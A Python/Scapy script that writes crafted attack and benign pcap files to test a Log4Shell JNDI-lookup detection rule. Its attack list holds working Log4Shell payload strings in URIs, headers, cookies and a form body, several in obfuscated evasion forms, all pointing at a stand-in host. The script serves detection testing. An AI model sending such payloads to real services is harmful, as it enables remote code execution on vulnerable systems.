#!/usr/bin/env python3
"""Crafted (offline, Scapy) HTTP traffic for rule 230.log4shell_jndi_lookup. Provenance: crafted, not a lab capture.
Writes attack.pcap (plain / scheme / header / obfuscation variants) and benign.pcap (look-alikes without a JNDI lookup).
Usage: gen_crafted.py <outdir>"""
import sys, os
from scapy.all import Ether, IP, TCP, Raw, wrpcap
C, S = "10.0.0.1", "10.0.0.2"
Ec = Ether(src="02:00:00:00:00:01", dst="02:00:00:00:00:02")
Es = Ether(src="02:00:00:00:00:02", dst="02:00:00:00:00:01")

def flow(sport, payload, dport=80):
    resp = b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nContent-Type: text/plain\r\n\r\nok"
    return [Ec/IP(src=C, dst=S)/TCP(sport=sport, dport=dport, flags="S", seq=100),
            Es/IP(src=S, dst=C)/TCP(sport=dport, dport=sport, flags="SA", seq=500, ack=101),
            Ec/IP(src=C, dst=S)/TCP(sport=sport, dport=dport, flags="A", seq=101, ack=501),
            Ec/IP(src=C, dst=S)/TCP(sport=sport, dport=dport, flags="PA", seq=101, ack=501)/Raw(payload),
            Es/IP(src=S, dst=C)/TCP(sport=dport, dport=sport, flags="PA", seq=501, ack=101+len(payload))/Raw(resp),
            Ec/IP(src=C, dst=S)/TCP(sport=sport, dport=dport, flags="A", seq=101+len(payload), ack=501+len(resp))]

def get(uri="/", headers=None):
    h = {"Host": "victim.example", "User-Agent": "curl/7.81.0", "Accept": "*/*"}
    h.update(headers or {})
    return ("GET %s HTTP/1.1\r\n" % uri + "".join("%s: %s\r\n" % kv for kv in h.items()) + "\r\n").encode()

def post(body, uri="/login"):
    return ("POST %s HTTP/1.1\r\nHost: victim.example\r\nUser-Agent: curl/7.81.0\r\n"
            "Content-Type: application/x-www-form-urlencoded\r\nContent-Length: %d\r\n\r\n%s" % (uri, len(body), body)).encode()

attack = [
 ("plain-uri-ldap",     get("/?x=${jndi:ldap://203.0.113.9:1389/a}")),
 ("plain-ua-ldap",      get("/", {"User-Agent": "${jndi:ldap://203.0.113.9:1389/a}"})),
 ("xapi-ldap",          get("/", {"X-Api-Version": "${jndi:ldap://203.0.113.9:1389/a}"})),
 ("xff-ldaps",          get("/", {"X-Forwarded-For": "${jndi:ldaps://203.0.113.9:636/a}"})),
 ("referer-rmi",        get("/", {"Referer": "${jndi:rmi://203.0.113.9:1099/a}"})),
 ("cookie-dns",         get("/", {"Cookie": "s=${jndi:dns://203.0.113.9/a}"})),
 ("upper-mixed",        get("/", {"X-Api-Version": "${JnDi:LDAP://203.0.113.9/a}"})),
 ("encoded-uri",        get("/?q=%24%7Bjndi%3Aldap%3A%2F%2F203.0.113.9%3A1389%2Fa%7D")),
 ("ev-lower-nested",    get("/", {"X-Api-Version": "${${lower:${lower:jndi}}:${lower:ldap}://203.0.113.9/a}"})),
 ("ev-upper-lower",     get("/", {"X-Api-Version": "${${lower:j}${upper:n}${lower:d}${upper:i}:${lower:l}d${lower:a}p://203.0.113.9/a}"})),
 ("ev-env-default",     get("/", {"X-Api-Version": "${${env:NaN:-j}ndi${env:NaN:-:}${env:NaN:-l}dap${env:NaN:-:}//203.0.113.9/a}"})),
 ("ev-colons-spaces",   get("/", {"X-Api-Version": "${${:  :  : : :::   :: :: :  :::-j}ndi:ldap://203.0.113.9/a}"})),
 ("ev-empty-key",       get("/", {"X-Api-Version": "${${::-j}${::-n}${::-d}${::-i}:${::-r}${::-m}${::-i}://203.0.113.9/a}"})),
 ("body-form",          post("user=admin&note=${jndi:ldap://203.0.113.9:1389/a}")),
 ("nonstd-port",        get("/", {"X-Api-Version": "${jndi:ldap://203.0.113.9/a}"})),
]
benign = [
 ("plain-get",          get("/index.html")),
 ("template-var",       get("/?tpl=Hello%20${user}")),
 ("env-lookup",         get("/", {"X-Api-Version": "${env:HOME}"})),
 ("lower-lookup",       get("/", {"X-Api-Version": "${lower:ABC}"})),
 ("default-lookup",     get("/", {"X-Api-Version": "${::-x}${::-y}"})),
 ("word-jndi",          get("/docs/jndi-tutorial?topic=jndi:ldap")),
 ("jndi-no-scheme",     get("/", {"X-Api-Version": "${jndi:java:comp/env}"})),
 ("ldap-url-no-lookup", get("/?redirect=ldap://directory.example/o=corp")),
 ("dollar-brace-js",    get("/?js=%24%7Bname%7D%20is%20ok")),
 ("post-form",          post("user=admin&note=hello+world+%24%7Bprice%7D")),
]
out = sys.argv[1] if len(sys.argv) > 1 else "."
os.makedirs(out, exist_ok=True)
for name, items, port in (("attack.pcap", attack, 80), ("benign.pcap", benign, 80)):
    pkts = []
    for i, (label, data) in enumerate(items):
        p = 8080 if label == "nonstd-port" else port
        pkts += flow(40000 + i, data, p)
    wrpcap(os.path.join(out, name), pkts)
    print(name, len(items), "flows")
